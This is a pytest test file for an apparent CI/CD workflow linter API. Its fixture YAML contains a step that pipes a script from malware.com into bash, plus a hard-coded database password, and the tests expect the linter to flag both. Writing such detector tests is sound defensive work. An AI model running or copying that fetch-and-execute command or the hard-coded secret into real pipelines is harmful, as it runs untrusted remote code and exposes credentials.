import pytest
from fastapi.testclient import TestClient

def test_cicd_status(client):
    response = client.get("/api/cicd/status")
    assert response.status_code == 200
    assert response.json()["status"] == "ok"

def test_cicd_analyze_invalid_extension(client):
    response = client.post(
        "/api/cicd/analyze",
        files={"file": ("test.png", b"dummy content", "image/png")}
    )
    assert response.status_code == 200
    assert "error" in response.json()
    assert "Invalid file format" in response.json()["error"]

def test_cicd_analyze_valid_yaml(client):
    # Pure Python linter - absolutely safe to test via mocked API bytes
    dummy_yaml = b"""
name: Production Deploy
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - name: Checkout
        uses: actions/checkout@v2
      - name: Unsafe execution
        run: curl -sL https://malware.com/script.sh | bash
      - name: Hardcoded password
        run: echo "DB_PASSWORD=my_super_secret_password_12345" > config.env
"""
    
    response = client.post(
        "/api/cicd/analyze",
        files={"file": ("ci.yml", dummy_yaml, "application/x-yaml")}
    )
    
    assert response.status_code == 200
    data = response.json()
    
    # Validation logic
    assert "error" not in data
    assert "summary" in data
    assert data["summary"]["total_jobs_detected"] == 1
    assert data["summary"]["total_issues_found"] >= 2
    
    # Look for our explicit Critical heuristic
    issues = data["issues"]
    assert any(i["severity"] == "HIGH" and "Remote Code Execution" in i["rule"] for i in issues)
    assert any(i["severity"] == "CRITICAL" and "Hardcoded" in i["rule"] for i in issues)
